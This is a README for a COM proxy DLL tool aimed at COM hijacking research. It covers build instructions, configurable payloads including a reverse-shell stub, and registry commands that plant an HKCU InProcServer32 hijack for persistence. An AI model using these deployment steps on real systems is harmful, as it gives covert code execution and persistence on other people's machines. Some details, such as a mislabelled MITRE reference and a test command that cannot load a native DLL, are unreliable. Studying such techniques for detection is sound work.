# COM Proxy DLL - Technical Documentation

## Overview

This project provides a complete COM proxy DLL implementation for security research,
demonstrating two methods of export forwarding and configurable payload execution.

**[WARNING]** Use only in authorized environments for legitimate security auditing,
penetration testing, or educational purposes. Unauthorized use may violate computer
crime laws.

---

## File Structure

```
proxy/
├── proxy.c          # Main DLL source code
├── proxy.h          # Header file with configurations and declarations
├── proxy.def        # Module definition file (Method A exports)
├── Makefile         # GNU Make build script (MinGW)
├── build.bat        # Windows batch build script (MSVC/MinGW)
└── README.md        # This documentation
```

---

## Features

### Payload Types

| Type | Description | Use Case |
|------|-------------|----------|
| 0 | MessageBox | Visual confirmation of DLL load |
| 1 | Reverse Shell Stub | Educational demonstration |
| 2 | None (logging only) | Stealthy testing |

### Export Forwarding Methods

#### Method A: .def File Forwarding
- Uses explicit forwarder syntax in `proxy.def`
- Format: `ExportName = TargetDLL.ExportName [@ordinal] [NONAME]`
- Pros: Clean, efficient, no runtime overhead
- Cons: Requires knowing all exports in advance

#### Method B: Manual Trampolines
- Uses `GetProcAddress` to resolve and call original functions
- Implemented in `Proxy_DllCanUnloadNow`, `Proxy_DllGetClassObject`, etc.
- Pros: Dynamic, can handle unknown exports
- Cons: Slight runtime overhead, requires caching pointers

### Configuration Macros

Define these via compiler flags or modify `proxy.h`:

```c
#define PAYLOAD_TYPE 0           // 0=MessageBox, 1=Shell, 2=None
#define MESSAGEBOX_TITLE "Title" // MessageBox title
#define MESSAGEBOX_TEXT "Text"   // MessageBox content
#define LEGIT_DLL_PATH L"C:\\Windows\\System32\\ole32.dll"
#define ENABLE_LOGGING 1         // 0=disabled, 1=enabled
#define RUN_PAYLOAD_IN_THREAD 1  // Run payload asynchronously
```

---

## Compilation

### Prerequisites

**MinGW-w64 (Linux/macOS/Windows):**
```bash
# Debian/Ubuntu
sudo apt-get install mingw-w64 binutils

# Fedora/RHEL
sudo dnf install mingw32-gcc mingw64-gcc

# Arch Linux
sudo pacman -S mingw-w64-gcc

# macOS (Homebrew)
brew install mingw-w64
```

**MSVC (Windows only):**
- Visual Studio Build Tools or full Visual Studio IDE
- Run from "Developer Command Prompt for VS"

### Building with MinGW (Makefile)

```bash
cd proxy/

# Build both architectures
make

# Build specific architecture
make x86      # 32-bit only
make x64      # 64-bit only

# Debug build with logging
make debug

# Release build (optimized)
make release

# Custom builds
make messagebox  # MessageBox payload
make noplayload  # No payload

# Clean up
make clean

# Show help
make help
```

### Building with MSVC (build.bat)

```cmd
cd proxy

REM Build with detected compiler
build.bat

REM Specific compiler
build.bat msvc
build.bat mingw

REM Build all variants
build.bat all

REM Clean
build.bat clean

REM Help
build.bat help
```

### Manual Compilation

**MinGW:**
```bash
# 64-bit
x86_64-w64-mingw32-gcc -shared -static-libgcc \
    -D PAYLOAD_TYPE=0 \
    -D ENABLE_LOGGING=1 \
    -o proxy.dll proxy.c proxy.def \
    -luser32 -lshell32 -lshlwapi \
    -Wl,--kill-at

# 32-bit
i686-w64-mingw32-gcc -shared -static-libgcc \
    -D PAYLOAD_TYPE=0 \
    -o proxy_x86.dll proxy.c proxy.def \
    -luser32 -lshell32 -lshlwapi
```

**MSVC:**
```cmd
cl /LD /nologo /MT /O2 ^
    /D PAYLOAD_TYPE=0 ^
    /D ENABLE_LOGGING=1 ^
    proxy.c proxy.def ^
    user32.lib shell32.lib shlwapi.lib
```

---

## Usage

### Step 1: Identify Target CLSID

Use the `pm_log_parser.py` script to analyze ProcMon logs:

```bash
python pm_log_parser.py procmon.csv candidates.json --verbose
```

### Step 2: Configure the Proxy

Edit `proxy.h` or use compiler defines:

```c
// Set the legitimate DLL path
#define LEGIT_DLL_PATH L"C:\\Windows\\System32\\target.dll"

// Choose payload type
#define PAYLOAD_TYPE 0  // MessageBox
```

### Step 3: Modify proxy.def

Update the forwarding target in `proxy.def`:

```
; Change 'ole32' to your target DLL name (without .dll extension)
DllCanUnloadNow     = targetdll.DllCanUnloadNow     @1 NONAME
DllGetClassObject   = targetdll.DllGetClassObject   @2 NONAME
```

### Step 4: Build the DLL

```bash
make x64
```

### Step 5: Deploy (Research Environment Only)

**For HKCU-based COM hijacking:**

```cmd
REM Copy DLL to desired location
copy proxy_x64.dll "%LOCALAPPDATA%\Microsoft\Windows\Shell\proxy.dll"

REM Create registry key (example CLSID)
reg add "HKCU\Software\Classes\CLSID\{YOUR-CLSID}\InProcServer32" ^
    /ve /t REG_SZ /d "%LOCALAPPDATA%\Microsoft\Windows\Shell\proxy.dll" /f

reg add "HKCU\Software\Classes\CLSID\{YOUR-CLSID}\InProcServer32" ^
    /v ThreadingModel /t REG_SZ /d "Apartment" /f
```

### Step 6: Trigger and Verify

Restart the target application or Explorer to trigger the COM loading.

Check logs at: `%LOCALAPPDATA%\proxy_dll.log`

---

## Error Handling

The proxy DLL handles the following error conditions:

| Condition | Behavior |
|-----------|----------|
| Legitimate DLL not found | Logs error, forwarded exports return failure codes |
| LoadLibrary fails | Logs GetLastError(), returns safe defaults |
| GetProcAddress fails | Cached pointer remains NULL, trampoline returns error |
| Payload execution fails | Logs error, continues normal operation |
| Thread creation fails | Falls back to synchronous payload execution |
| Environment expansion fails | Uses original path string |

---

## Testing

### Verify DLL Exports

```bash
# Using dumpbin (MSVC)
dumpbin /exports proxy_x64.dll

# Using objdump (MinGW)
x86_64-w64-mingw32-objdump -p proxy_x64.dll

# Using pefile (Python)
python -c "import pefile; p=pefile.PE('proxy_x64.dll'); print(p.dump_info())"
```

### Test Loading

```cmd
REM Using rundll32 (if DLL has callable exports)
rundll32.exe proxy_x64.dll,EntryPoint

REM Using PowerShell
powershell -c "[System.Reflection.Assembly]::LoadFrom('proxy_x64.dll')"
```

### Monitor Behavior

Use Process Monitor to observe:
1. Registry access attempts
2. DLL load operations
3. File system activity (log file creation)

---

## Architecture Details

### DllMain Flow

```
DLL_PROCESS_ATTACH
├── DisableThreadLibraryCalls()
├── InitializeCriticalSection()
├── ExpandEnvironmentPath() for log and DLL paths
├── Check if legitimate DLL exists
├── LoadLibrary(legitimate_dll)
├── GetProcAddress() for all exports
├── CreateThread(PayloadThread) [if RUN_PAYLOAD_IN_THREAD]
└── Return TRUE

DLL_PROCESS_DETACH
├── EnterCriticalSection()
├── FreeLibrary(legitimate_dll)
├── Clear cached pointers
├── LeaveCriticalSection()
├── DeleteCriticalSection()
└── Return TRUE
```

### Export Resolution Priority

1. **Method A (.def forwarding)**: Handled by Windows loader
2. **Method B (trampolines)**: Runtime resolution via GetProcAddress

If both are present, Method A takes precedence (loader handles it before code runs).

---

## Security Research Applications

This tool is designed for:

1. **COM Hijacking Analysis**: Understand how applications locate COM classes
2. **Persistence Mechanism Study**: Learn HKCU-based persistence techniques
3. **DLL Proxying Research**: Study export forwarding mechanisms
4. **Blue Team Training**: Detect and analyze COM-based attacks
5. **Red Team Operations**: Authorized penetration testing

---

## Legal Disclaimer

**[WARNING]** This software is provided for educational and research purposes only.

- Use only in environments you own or have explicit authorization to test
- Unauthorized access to computer systems is illegal in most jurisdictions
- The authors assume no liability for misuse of this software
- Compliance with all applicable laws is the user's responsibility

Relevant laws may include:
- Computer Fraud and Abuse Act (CFAA) - USA
- Computer Misuse Act - UK  
- Cybercrime laws in your jurisdiction

---

## References

- Microsoft Docs: [COM Server Implementation](https://docs.microsoft.com/en-us/windows/win32/com/server-implementations)
- Microsoft Docs: [DllRegisterServer](https://docs.microsoft.com/en-us/windows/win32/api/oleidl/nf-oleidl-dllregisterserver)
- MITRE ATT&CK: [T1547.015 - Active Setup](https://attack.mitre.org/techniques/T1547/015/)
- Black Hills InfoSec: [COM Hijacking Explained](https://www.blackhillsinfosec.com/com-hijacking-explained/)

---

## Version History

| Version | Date | Changes |
|---------|------|---------|
| 1.0.0 | 2024 | Initial release |

---

## Contributing

For security reasons, please do not submit pull requests that:
- Add malicious payloads beyond educational demonstrations
- Remove warning disclaimers
- Obfuscate code intent

Bug reports and documentation improvements are welcome.
